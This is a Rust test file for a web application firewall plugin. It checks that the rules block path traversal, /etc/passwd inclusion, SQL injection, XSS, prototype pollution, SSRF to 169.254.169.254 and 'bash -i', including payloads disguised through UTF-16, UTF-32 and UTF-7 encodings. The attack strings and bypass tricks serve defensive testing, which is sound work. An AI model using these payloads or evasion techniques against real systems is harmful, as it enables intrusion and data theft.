            PluginResult::Reject { status_code, .. } => {
                assert_eq!(status_code, 403, "status for {}", case.query)
            }
            other => panic!("expected reject for {}, got {other:?}", case.query),
        }
        if case.expect_pathtrav {
            assert!(
                monitored(&req, "FE-PATHTRAV-001") || monitored(&req, "FE-PATHTRAV-002"),
                "expected PATHTRAV hit for {}, hits={:?}",
                case.query,
                req.metadata.get("waf.rule_hits")
            );
        } else {
            assert!(
                !monitored(&req, "FE-PATHTRAV-001") && !monitored(&req, "FE-PATHTRAV-002"),
                "unexpected PATHTRAV hit for {}, hits={:?}",
                case.query,
                req.metadata.get("waf.rule_hits")
            );
        }
        if case.expect_lfi {
            assert!(
                monitored(&req, "FE-LFI-001"),
                "expected LFI hit for {}, hits={:?}",
                case.query,
                req.metadata.get("waf.rule_hits")
            );
        }
        assert_eq!(
            req.raw_query_string(),
            Some(case.query),
            "inspection must not rewrite forwarded query bytes"
        );
    }
}

#[tokio::test]
async fn query_malformed_percent_plus_and_benign_literals_are_not_traversal() {
    let plugin = pathtrav_lfi_enforced_waf();
    for query in [
        "file=..%2",
        "file=..%2Getc",
        "file=..%zz",
        "q=100% sure",
        "q=SAVE50%25",
        "q=hello+world",
        "file=%2fhome%2fuser",
        "q=%2f",
        // Four percent layers is past the documented 3-round cap, so LFI must
        // not see `/etc/passwd` (and PATHTRAV must not be synthesized either).
        "file=%2525252Fetc%2525252Fpasswd",
    ] {
        let mut req = ctx("GET", "/w/rec");
        req.set_raw_query_string(query.into());
        let result = plugin.authorize(&mut req).await;
        assert!(
            matches!(result, PluginResult::Continue),
            "expected continue for {query}, got {result:?}"
        );
        assert!(
            !monitored(&req, "FE-PATHTRAV-001")
                && !monitored(&req, "FE-PATHTRAV-002")
                && !monitored(&req, "FE-LFI-001"),
            "benign/malformed query {query} must not hit PATHTRAV/LFI, hits={:?}",
            req.metadata.get("waf.rule_hits")
        );
        assert_eq!(req.raw_query_string(), Some(query));
    }
}

#[tokio::test]
async fn query_xss_percent_decode_is_unchanged() {
    let plugin = waf(json!({
        "mode": "enforce",
        "rule_modes": { "FE-XSS-001": "enforce" }
    }))
    .unwrap();
    let mut req = ctx("GET", "/search");
    req.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());

    let result = plugin.authorize(&mut req).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected XSS reject, got {other:?}"),
    }
    assert_eq!(
        req.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-XSS-001")
    );
}

#[tokio::test]
async fn encoded_ampersand_does_not_smuggle_an_extra_query_key() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "mode": "enforce",
        "custom_rules": [{
            "id": "CUSTOM-SMUGGLE-KEY",
            "name": "smuggled key",
            "category": "custom",
            "severity": "high",
            "target": "query_keys",
            "pattern": "^smuggled$",
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut smuggled = ctx("GET", "/search");
    smuggled.set_raw_query_string("q=ok%26smuggled=1".into());
    let result = plugin.authorize(&mut smuggled).await;
    assert!(
        matches!(result, PluginResult::Continue),
        "encoded '&' inside a value must not become a second pair, got {result:?}"
    );

    let mut real = ctx("GET", "/search");
    real.set_raw_query_string("smuggled=1".into());
    let result = plugin.authorize(&mut real).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("literal smuggled key must still match, got {other:?}"),
    }
}

#[tokio::test]
async fn h3_style_raw_query_params_still_decode_slash_for_lfi() {
    let plugin = pathtrav_lfi_enforced_waf();
    let mut req = ctx("GET", "/w/rec");
    req.query_params
        .insert("file".into(), "%2Fetc%2Fpasswd".into());

    let result = plugin.authorize(&mut req).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected LFI reject on raw materialized value, got {other:?}"),
    }
    assert!(monitored(&req, "FE-LFI-001"));
}

fn custom_full_url_waf(id: &str, category: &str, pattern: &str) -> Waf {
    waf(json!({
        "include_default_rules": false,
        "mode": "enforce",
        "custom_rules": [{
            "id": id,
            "name": id,
            "category": category,
            "severity": "high",
            "target": "full_url",
            "pattern": pattern,
            "action": "enforce"
        }]
    }))
    .unwrap()
}

#[tokio::test]
async fn builtin_fullurl_pathtrav_lfi_still_catch_encoded_query_slash() {
    let plugin = pathtrav_lfi_enforced_waf();

    let mut trav = ctx("GET", "/w/rec");
    trav.set_raw_query_string("file=..%2fetc%2Fpasswd".into());
    let result = plugin.authorize(&mut trav).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected built-in PATHTRAV reject, got {other:?}"),
    }
    assert!(
        monitored(&trav, "FE-PATHTRAV-001") || monitored(&trav, "FE-PATHTRAV-002"),
        "built-in PATHTRAV must still see decoded `%2f`, hits={:?}",
        trav.metadata.get("waf.rule_hits")
    );
    assert_eq!(trav.raw_query_string(), Some("file=..%2fetc%2Fpasswd"));

    let mut lfi = ctx("GET", "/w/rec");
    lfi.set_raw_query_string("file=%2Fetc%2Fpasswd".into());
    let result = plugin.authorize(&mut lfi).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected built-in LFI reject, got {other:?}"),
    }
    assert!(monitored(&lfi, "FE-LFI-001"));
    assert_eq!(lfi.raw_query_string(), Some("file=%2Fetc%2Fpasswd"));
}

#[tokio::test]
async fn custom_fullurl_lfi_or_path_traversal_category_does_not_mirror_canonical_query() {
    // A custom FullUrl rule merely labeled `lfi` / `path_traversal` must not
    // inherit the built-in pack's decoded query-value mirror. Category is
    // operator-facing metadata; the declared target stays `full_url`.
    for category in ["lfi", "path_traversal"] {
        let lfi_plugin = custom_full_url_waf(
            "CUSTOM-FULLURL-LFI",
            category,
            r"(?i)(?:/etc/passwd|/proc/self/|c:\\windows\\|php://filter|expect://|file:///)",
        );
        let mut encoded_lfi = ctx("GET", "/w/rec");
        encoded_lfi.set_raw_query_string("file=%2Fetc%2Fpasswd".into());
        let result = lfi_plugin.authorize(&mut encoded_lfi).await;
        assert!(
            matches!(result, PluginResult::Continue),
            "custom FullUrl labeled {category} must not decode `%2f`, got {result:?}"
        );
        assert!(
            !monitored(&encoded_lfi, "CUSTOM-FULLURL-LFI"),
            "undeclared canonical-query mirror for category={category}, hits={:?}",
            encoded_lfi.metadata.get("waf.rule_hits")
        );
        assert_eq!(encoded_lfi.raw_query_string(), Some("file=%2Fetc%2Fpasswd"));

        let trav_plugin = custom_full_url_waf("CUSTOM-FULLURL-TRAV", category, r"(?:\.\./|\.\.\\)");
        let mut encoded_trav = ctx("GET", "/w/rec");
        encoded_trav.set_raw_query_string("file=..%2fetc%2Fpasswd".into());
        let result = trav_plugin.authorize(&mut encoded_trav).await;
        assert!(
            matches!(result, PluginResult::Continue),
            "custom FullUrl labeled {category} must not decode `%2f`, got {result:?}"
        );
        assert!(!monitored(&encoded_trav, "CUSTOM-FULLURL-TRAV"));
        assert_eq!(
            encoded_trav.raw_query_string(),
            Some("file=..%2fetc%2Fpasswd")
        );
    }
}

#[tokio::test]
async fn changing_waf_rule_category_cannot_alter_scan_targets() {
    let encoded_query = "file=%2Fetc%2Fpasswd";
    let literal_query = "file=/etc/passwd";
    let pattern = r"(?i)/etc/passwd";
    let mut encoded_outcomes = Vec::new();
    let mut literal_outcomes = Vec::new();

    for category in ["lfi", "path_traversal", "custom", "encoding_evasion"] {
        let plugin = custom_full_url_waf("CUSTOM-FULLURL", category, pattern);

        let mut encoded = ctx("GET", "/w/rec");
        encoded.set_raw_query_string(encoded_query.into());
        let encoded_result = plugin.authorize(&mut encoded).await;
        let encoded_hit = monitored(&encoded, "CUSTOM-FULLURL");
        encoded_outcomes.push((
            matches!(encoded_result, PluginResult::Reject { .. }),
            encoded_hit,
        ));
        assert!(
            !encoded_hit,
            "encoded `%2f` must not match declared FullUrl for category={category}"
        );
        assert_eq!(encoded.raw_query_string(), Some(encoded_query));

        let mut literal = ctx("GET", "/w/rec");
        literal.set_raw_query_string(literal_query.into());
        let literal_result = plugin.authorize(&mut literal).await;
        let literal_hit = monitored(&literal, "CUSTOM-FULLURL");
        literal_outcomes.push((
            matches!(literal_result, PluginResult::Reject { .. }),
            literal_hit,
        ));
        assert!(
            literal_hit,
            "literal `/etc/passwd` must still match declared FullUrl for category={category}"
        );
        match literal_result {
            PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
            other => panic!("expected literal FullUrl reject for {category}, got {other:?}"),
        }
        assert_eq!(literal.raw_query_string(), Some(literal_query));
    }

    assert!(
        encoded_outcomes.windows(2).all(|pair| pair[0] == pair[1]),
        "encoded outcomes must be identical across categories: {encoded_outcomes:?}"
    );
    assert!(
        literal_outcomes.windows(2).all(|pair| pair[0] == pair[1]),
        "literal outcomes must be identical across categories: {literal_outcomes:?}"
    );
}

#[tokio::test]
async fn disabled_default_rules_are_skipped() {
    let plugin = waf(json!({
        "mode": "monitor",
        "disabled_default_rules": ["FE-XSS-001"],
        "rule_modes": { "FE-XSS-001": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert!(
        !ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-XSS-001"))
    );
}

#[tokio::test]
async fn paranoia_level_filters_custom_rules() {
    let config = json!({
        "include_default_rules": false,
        "custom_rules": [
            {
                "id": "CUSTOM-PL1",
                "name": "pl1",
                "category": "custom",
                "target": "query_values",
                "match_kind": "contains",
                "pattern": "never-matches",
                "action": "enforce",
                "paranoia_min": 1
            },
            {
                "id": "CUSTOM-PL2",
                "name": "pl2",
                "category": "custom",
                "target": "query_values",
                "match_kind": "contains",
                "pattern": "needle",
                "action": "enforce",
                "paranoia_min": 2
            }
        ]
    });

    let plugin = waf(config.clone()).unwrap();
    let mut low_ctx = ctx("GET", "/search");
    low_ctx.set_raw_query_string("q=needle".into());
    let result = plugin.authorize(&mut low_ctx).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(
        !low_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-PL2"))
    );

    let mut high_config = config;
    high_config["paranoia_level"] = json!(2);
    let plugin = waf(high_config).unwrap();
    let mut high_ctx = ctx("GET", "/search");
    high_ctx.set_raw_query_string("q=needle".into());
    let result = plugin.authorize(&mut high_ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        high_ctx
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("CUSTOM-PL2")
    );
}

#[tokio::test]
async fn inspect_multipart_gates_body_scanning() {
    let default_plugin = waf(json!({
        "rule_modes": { "FE-CMD-002": "enforce" }
    }))
    .unwrap();
    let mut default_ctx = ctx("POST", "/upload");
    default_ctx.headers.insert(
        "content-type".into(),
        "multipart/form-data; boundary=abc".into(),
    );
    let headers = default_ctx.headers.clone();

    let result = default_plugin
        .on_final_request_body_with_context(&mut default_ctx, &headers, b"bash -i")
        .await;
    // Not scanned: refused for its type by the fail-closed default instead.
    assert!(refused_as_unlisted(&result, &default_ctx));

    let multipart_plugin = waf(json!({
        "inspect_multipart": true,
        "rule_modes": { "FE-CMD-002": "enforce" }
    }))
    .unwrap();
    let mut multipart_ctx = ctx("POST", "/upload");
    multipart_ctx.headers.insert(
        "content-type".into(),
        "multipart/form-data; boundary=abc".into(),
    );
    let headers = multipart_ctx.headers.clone();

    let result = multipart_plugin
        .on_final_request_body_with_context(&mut multipart_ctx, &headers, b"bash -i")
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
}

#[tokio::test]
async fn level_one_sqli_blocks_query_and_body_mirrors_without_broadening_union() {
    let plugin = recommended_enforcing_waf();

    let (text_result, text_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", b"1 UNION SELECT password").await;
    assert!(matches!(text_result, PluginResult::Reject { .. }));
    assert_eq!(
        text_ctx
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-SQLI-001-B")
    );

    let (json_result, json_ctx) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"q":"1 UNION SELECT password"}"#,
    )
    .await;
    assert!(matches!(json_result, PluginResult::Reject { .. }));
    assert!(monitored(&json_ctx, "FE-SQLI-001-B"));

    let mut query_ctx = ctx("GET", "/waf");
    query_ctx.set_raw_query_string("q=1%20UNION%20SELECT%20password".into());
    let query_result = plugin.authorize(&mut query_ctx).await;
    assert!(matches!(query_result, PluginResult::Reject { .. }));
    assert!(monitored(&query_ctx, "FE-SQLI-001"));

    let (benign_result, benign_ctx) = scan_body_with_content_type(
        &plugin,
        "text/plain",
        b"The labor union met yesterday to select its chair.",
    )
    .await;
    assert!(matches!(benign_result, PluginResult::Continue));
    assert!(!monitored(&benign_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn level_one_sqli_matches_inline_comment_separator_and_unspaced_tautology() {
    let plugin = recommended_enforcing_waf();

    // `UNION/**/SELECT` is accepted by MySQL, PostgreSQL and MSSQL. It carries
    // none of the decode triggers (`%`, `+`, `\`, `&`) that gate the layered
    // normaliser, so the raw text is what the level-1 rules have to match.
    let mut query_ctx = ctx("GET", "/waf");
    query_ctx.set_raw_query_string("id=1%20UNION/**/SELECT%20password%20FROM%20users".into());
    let query_result = plugin.authorize(&mut query_ctx).await;
    assert!(matches!(query_result, PluginResult::Reject { .. }));
    assert!(monitored(&query_ctx, "FE-SQLI-001"));

    let (body_result, body_ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded",
        b"id=1 UNION/**/SELECT password FROM users",
    )
    .await;
    assert!(matches!(body_result, PluginResult::Reject { .. }));
    assert!(monitored(&body_ctx, "FE-SQLI-001-B"));

    // A comment in both separator positions of `UNION [ALL] SELECT`.
    let (both_result, both_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", b"UNION/*x*/ALL/*y*/SELECT").await;
    assert!(matches!(both_result, PluginResult::Reject { .. }));
    assert!(monitored(&both_ctx, "FE-SQLI-001-B"));

    // Stacked statement behind a comment.
    let (stacked_result, stacked_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", b";/**/DROP TABLE users").await;
    assert!(matches!(stacked_result, PluginResult::Reject { .. }));
    assert!(monitored(&stacked_ctx, "FE-SQLI-003-B"));

    // The canonical unspaced `||` tautology: the `\|\|` alternative used to
    // require whitespace after the operator, which made it dead.
    let mut tautology_query_ctx = ctx("GET", "/waf");
    tautology_query_ctx.set_raw_query_string("id=1%27%7C%7C1%3D1".into());
    let tautology_query_result = plugin.authorize(&mut tautology_query_ctx).await;
    assert!(matches!(
        tautology_query_result,
        PluginResult::Reject { .. }
    ));
    assert!(monitored(&tautology_query_ctx, "FE-SQLI-002"));

    let (tautology_body_result, tautology_body_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", b"id=1'||1=1").await;
    assert!(matches!(tautology_body_result, PluginResult::Reject { .. }));
    assert!(monitored(&tautology_body_ctx, "FE-SQLI-002-B"));

    // Regression guard: the spaced `or` branch still matches, and still needs
    // at least one separator so a token like `orX` cannot hit.
    let (or_result, or_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", b"id=1' or 1=1").await;
    assert!(matches!(or_result, PluginResult::Reject { .. }));
    assert!(monitored(&or_ctx, "FE-SQLI-002-B"));
}

#[tokio::test]
async fn level_one_sqli_comment_separator_keeps_benign_comment_bodies_passing() {
    let plugin = recommended_enforcing_waf();

    // A `SELECT` with an inline comment but no `UNION`: the union signature
    // must not widen into "any SELECT near a comment".
    let (select_result, select_ctx) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"note":"SELECT /* legit */ name"}"#,
    )
    .await;
    assert!(matches!(select_result, PluginResult::Continue));
    assert!(!monitored(&select_ctx, "FE-SQLI-001-B"));

    // A bare comment token with no SQL keyword. `FE-SQLI-004-B` is the
    // paranoia-2 catch-all, so it must stay silent at the default level 1.
    let (comment_result, comment_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", b"style /* comment */ block").await;
    assert!(matches!(comment_result, PluginResult::Continue));
    assert!(!monitored(&comment_ctx, "FE-SQLI-004-B"));
}

#[tokio::test]
async fn paranoia_two_records_sql_comment_token_in_body() {
    let plugin = waf(json!({ "mode": "monitor", "paranoia_level": 2 })).unwrap();

    let (_result, comment_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", b"style /* comment */ block").await;
    assert!(monitored(&comment_ctx, "FE-SQLI-004-B"));
}

#[tokio::test]
async fn prototype_pollution_blocks_decoded_query_keys_values_and_json_body() {
    let plugin = recommended_enforcing_waf();

    let mut proto_key_ctx = ctx("GET", "/waf");
    proto_key_ctx.set_raw_query_string("__proto__[admin]=true".into());
    let proto_key_result = plugin.authorize(&mut proto_key_ctx).await;
    assert!(matches!(proto_key_result, PluginResult::Reject { .. }));
    assert!(monitored(&proto_key_ctx, "FE-PROTO-001-Q"));

    let mut encoded_key_ctx = ctx("GET", "/waf");
    encoded_key_ctx.set_raw_query_string("%5F%5Fproto%5F%5F%5Badmin%5D=true".into());
    let encoded_key_result = plugin.authorize(&mut encoded_key_ctx).await;
    assert!(matches!(encoded_key_result, PluginResult::Reject { .. }));
    assert!(monitored(&encoded_key_ctx, "FE-PROTO-001-Q"));

    let mut constructor_key_ctx = ctx("GET", "/waf");
    constructor_key_ctx.set_raw_query_string("constructor[prototype][x]=1".into());
    let constructor_key_result = plugin.authorize(&mut constructor_key_ctx).await;
    assert!(matches!(
        constructor_key_result,
        PluginResult::Reject { .. }
    ));
    assert!(monitored(&constructor_key_ctx, "FE-PROTO-002-Q"));

    let mut proto_value_ctx = ctx("GET", "/waf");
    proto_value_ctx.set_raw_query_string("field=%5F%5Fproto%5F%5F".into());
    let proto_value_result = plugin.authorize(&mut proto_value_ctx).await;
    assert!(matches!(proto_value_result, PluginResult::Reject { .. }));
    assert!(monitored(&proto_value_ctx, "FE-PROTO-001-QV"));

    let (body_result, body_ctx) =
        scan_body_with_content_type(&plugin, "application/json", br#"{"__proto__":{"x":1}}"#).await;
    assert!(matches!(body_result, PluginResult::Reject { .. }));
    assert!(monitored(&body_ctx, "FE-PROTO-001"));

    let mut benign_ctx = ctx("GET", "/waf");
    benign_ctx.set_raw_query_string("prototype[admin]=true".into());
    let benign_result = plugin.authorize(&mut benign_ctx).await;
    assert!(matches!(benign_result, PluginResult::Continue));
    assert!(!monitored(&benign_ctx, "FE-PROTO-001-Q"));
}

#[tokio::test]
async fn utf16_body_rules_block_declared_endianness_and_keep_utf8_coverage() {
    let plugin = recommended_enforcing_waf();
    let payload = "http://169.254.169.254/";

    let utf16le = encode_utf16(payload, false);
    let (le_result, le_ctx) =
        scan_body_with_content_type(&plugin, "text/plain; charset=utf-16le", &utf16le).await;
    assert!(matches!(le_result, PluginResult::Reject { .. }));
    assert!(monitored(&le_ctx, "FE-SSRF-001"));

    let utf16be = encode_utf16(payload, true);
    let (be_result, be_ctx) =
        scan_body_with_content_type(&plugin, "text/plain; charset=utf-16be", &utf16be).await;
    assert!(matches!(be_result, PluginResult::Reject { .. }));
    assert!(monitored(&be_ctx, "FE-SSRF-001"));

    let (utf8_result, utf8_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", payload.as_bytes()).await;
    assert!(matches!(utf8_result, PluginResult::Reject { .. }));
    assert!(monitored(&utf8_ctx, "FE-SSRF-001"));

    let (benign_result, benign_ctx) = scan_body_with_content_type(
        &plugin,
        "text/plain; charset=utf-16le",
        &encode_utf16("ordinary request body", false),
    )
    .await;
    assert!(matches!(benign_result, PluginResult::Continue));
    assert!(!monitored(&benign_ctx, "FE-SSRF-001"));

    // A single dangling byte must not disable transcoding: WHATWG
    // `TextDecoder`, `new String(b, "UTF-16LE")`, and .NET
    // `Encoding.Unicode` all substitute U+FFFD and keep parsing, so the
    // backend still sees the payload. Decode lossily and block.
    let mut truncated = encode_utf16(payload, false);
    truncated.pop();
    let (truncated_result, truncated_ctx) =
        scan_body_with_content_type(&plugin, "text/plain; charset=utf-16le", &truncated).await;
    assert!(matches!(truncated_result, PluginResult::Reject { .. }));
    assert!(monitored(&truncated_ctx, "FE-SSRF-001"));
}

#[tokio::test]
async fn utf16_charset_bom_disagreement_scans_both_readings() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let form_le = "application/x-www-form-urlencoded; charset=utf-16le";

    // `FE FF` is a UTF-16BE BOM, but the declaration says little-endian. A
    // backend honouring the declared charset reads `FE FF` as the harmless
    // noncharacter U+FFFE and then the payload, so dropping every view on the
    // disagreement is a one-shot bypass. Both readings must be scanned.
    let hostile = with_bom(&[0xFE, 0xFF], &encode_utf16(payload, false));
    let (result, ctx) = scan_body_with_content_type(&plugin, form_le, &hostile).await;
    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "declaration-honouring reading of a charset/BOM disagreement must be scanned"
    );
    assert!(monitored(&ctx, "FE-SQLI-001-B"));

    // The BOM-honouring reading is still scanned too: here the declaration is
    // little-endian while the body really is big-endian behind its BOM.
    let bom_reading = with_bom(&[0xFE, 0xFF], &encode_utf16(payload, true));
    let (bom_result, bom_ctx) = scan_body_with_content_type(&plugin, form_le, &bom_reading).await;
    assert!(matches!(bom_result, PluginResult::Reject { .. }));
    assert!(monitored(&bom_ctx, "FE-SQLI-001-B"));

    let (benign_result, benign_ctx) = scan_body_with_content_type(
        &plugin,
        form_le,
        &with_bom(&[0xFE, 0xFF], &encode_utf16("ordinary request body", false)),
    )
    .await;
    assert!(matches!(benign_result, PluginResult::Continue));
    assert!(!monitored(&benign_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn whatwg_utf16le_charset_labels_transcode_like_utf16le() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let body = encode_utf16(payload, false);

    // WHATWG lists these as UTF-16LE labels. Before they were recognized the
    // body was scanned as NUL-interleaved ASCII and no body-text rule matched.
    for label in [
        "utf-16le",
        "unicode",
        "ucs-2",
        "iso-10646-ucs-2",
        "unicodefeff",
        "csunicode",
    ] {
        let content_type = format!("application/x-www-form-urlencoded; charset={label}");
        let (result, ctx) = scan_body_with_content_type(&plugin, &content_type, &body).await;
        assert!(
            matches!(result, PluginResult::Reject { .. }),
            "charset={label} must transcode like utf-16le"
        );
        assert!(monitored(&ctx, "FE-SQLI-001-B"), "charset={label}");
    }

    let (benign_result, benign_ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded; charset=unicode",
        &encode_utf16("ordinary request body", false),
    )
    .await;
    assert!(matches!(benign_result, PluginResult::Continue));
    assert!(!monitored(&benign_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn uninspectable_declared_charset_records_encoding_special() {
    // FE-ENCODING-001 is opt-in-enforce, so name it explicitly to assert on
    // the reject rather than only on the monitored hit.
    let plugin = waf(json!({
        "rule_modes": { "FE-ENCODING-001": "enforce" }
    }))
    .unwrap();

    // UTF-7 encodes `<script>` as `+ADw-script+AD4-`: pure ASCII cover text
    // that no body-text rule matches, while the backend parses a script tag.
    // The WAF does not transcode UTF-7, so it reports the charset itself.
    let (utf7_result, utf7_ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded; charset=utf-7",
        b"q=+ADw-script+AD4-",
    )
    .await;
    assert!(matches!(utf7_result, PluginResult::Reject { .. }));
    assert!(monitored(&utf7_ctx, "FE-ENCODING-001"));

    for label in ["iso-2022-jp", "hz-gb-2312", "ibm037", "cp037"] {
        let content_type = format!("application/x-www-form-urlencoded; charset={label}");
        let (result, ctx) =
            scan_body_with_content_type(&plugin, &content_type, b"q=+ADw-script+AD4-").await;
        assert!(
            matches!(result, PluginResult::Reject { .. }),
            "charset={label} must be reported"
        );
        assert!(monitored(&ctx, "FE-ENCODING-001"), "charset={label}");
    }

    // An ordinary UTF-8 body with the same bytes is not flagged.
    let (utf8_result, utf8_ctx) = scan_body_with_content_type(
        &plugin,
        "application/json; charset=utf-8",
        br#"{"q":"+ADw-script+AD4-"}"#,
    )
    .await;
    assert!(matches!(utf8_result, PluginResult::Continue));
    assert!(!monitored(&utf8_ctx, "FE-ENCODING-001"));
}

#[tokio::test]
async fn utf16_transcoding_does_not_widen_binary_or_multipart_body_gates() {
    let plugin = recommended_enforcing_waf();
    let body = encode_utf16("http://169.254.169.254/", false);

    let (binary_result, binary_ctx) =
        scan_body_with_content_type(&plugin, "application/octet-stream; charset=utf-16le", &body)
            .await;
    assert!(refused_as_unlisted(&binary_result, &binary_ctx));
    assert!(!monitored(&binary_ctx, "FE-SSRF-001"));

    let (multipart_result, multipart_ctx) = scan_body_with_content_type(
        &plugin,
        "multipart/form-data; boundary=abc; charset=utf-16le",
        &body,
    )
    .await;
    assert!(refused_as_unlisted(&multipart_result, &multipart_ctx));
    assert!(!monitored(&multipart_ctx, "FE-SSRF-001"));

    let multipart_plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "paranoia_level": 1,
        "inspect_multipart": true
    }))
    .unwrap();
    let (opted_in_result, opted_in_ctx) = scan_body_with_content_type(
        &multipart_plugin,
        "multipart/form-data; boundary=abc; charset=utf-16le",
        &body,
    )
    .await;
    assert!(matches!(opted_in_result, PluginResult::Reject { .. }));
    assert!(monitored(&opted_in_ctx, "FE-SSRF-001"));
}

#[tokio::test]
async fn utf32_body_rules_block_declared_endianness_with_and_without_bom() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let form_le = "application/x-www-form-urlencoded; charset=utf-32le";
    let form_be = "application/x-www-form-urlencoded; charset=utf-32be";

    let utf32le = encode_utf32(payload, false);
    let (le_result, le_ctx) = scan_body_with_content_type(&plugin, form_le, &utf32le).await;
    assert!(matches!(le_result, PluginResult::Reject { .. }));
    assert!(monitored(&le_ctx, "FE-SQLI-001-B"));

    let utf32be = encode_utf32(payload, true);
    let (be_result, be_ctx) = scan_body_with_content_type(&plugin, form_be, &utf32be).await;
    assert!(matches!(be_result, PluginResult::Reject { .. }));
    assert!(monitored(&be_ctx, "FE-SQLI-001-B"));

    let le_bom = with_bom(UTF32_LE_BOM, &utf32le);
    let (le_bom_result, le_bom_ctx) = scan_body_with_content_type(&plugin, form_le, &le_bom).await;
    assert!(matches!(le_bom_result, PluginResult::Reject { .. }));
    assert!(monitored(&le_bom_ctx, "FE-SQLI-001-B"));

    let be_bom = with_bom(UTF32_BE_BOM, &utf32be);
    let (be_bom_result, be_bom_ctx) = scan_body_with_content_type(&plugin, form_be, &be_bom).await;
    assert!(matches!(be_bom_result, PluginResult::Reject { .. }));
    assert!(monitored(&be_bom_ctx, "FE-SQLI-001-B"));

    let (benign_result, benign_ctx) = scan_body_with_content_type(
        &plugin,
        form_le,
        &encode_utf32("ordinary request body", false),
    )
    .await;
    assert!(matches!(benign_result, PluginResult::Continue));
    assert!(!monitored(&benign_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn utf32le_bom_is_not_misdecoded_as_utf16le_bom() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    // `FF FE 00 00` is the UTF-32LE BOM and also starts with the UTF-16LE
    // BOM `FF FE`. No charset is declared, so only BOM detection selects
    // the decoder; checking UTF-16 first would skip two bytes, scan
    // NUL-padded UTF-16, and miss FE-SQLI-001-B.
    let body = with_bom(UTF32_LE_BOM, &encode_utf32(payload, false));
    let (result, ctx) =
        scan_body_with_content_type(&plugin, "application/x-www-form-urlencoded", &body).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(monitored(&ctx, "FE-SQLI-001-B"));

    // The same payload with a real UTF-16LE BOM still transcodes as UTF-16.
    let utf16_bom_body = with_bom(UTF16_LE_BOM, &encode_utf16(payload, false));
    let (utf16_result, utf16_ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded",
        &utf16_bom_body,
    )
    .await;
    assert!(matches!(utf16_result, PluginResult::Reject { .. }));
    assert!(monitored(&utf16_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn ambiguous_ffef0000_prefix_scans_both_utf32le_and_utf16le_readings() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";

    // `FF FE 00 00` is a UTF-32LE BOM *and* a UTF-16LE BOM followed by
    // U+0000. Unicode makes UTF-32LE the correct reading, so committing to
    // it alone leaves a backend that has no UTF-32 support -- which reads
    // these exact bytes as UTF-16LE -- looking at an unscanned payload.
    // Here the UTF-32 reading is not even well formed (the remainder is not
    // a whole number of 4-byte units), and the raw/lossy scan sees only
    // NUL-interleaved ASCII, which no rule matches. Only scanning the
    // UTF-16LE reading catches this.
    let body = with_bom(UTF32_LE_BOM, &encode_utf16(payload, false));
    let (result, ctx) =
        scan_body_with_content_type(&plugin, "application/x-www-form-urlencoded", &body).await;
    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "UTF-16LE reading of an ambiguous FF FE 00 00 body must still be scanned"
    );
    assert!(monitored(&ctx, "FE-SQLI-001-B"));

    // A charset that names the UTF-32 family settles the width, so the
    // UTF-32LE reading is authoritative and still blocks on its own.
    let utf32_body = with_bom(UTF32_LE_BOM, &encode_utf32(payload, false));
    let (utf32_result, utf32_ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded; charset=utf-32",
        &utf32_body,
    )
    .await;
    assert!(matches!(utf32_result, PluginResult::Reject { .. }));
    assert!(monitored(&utf32_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
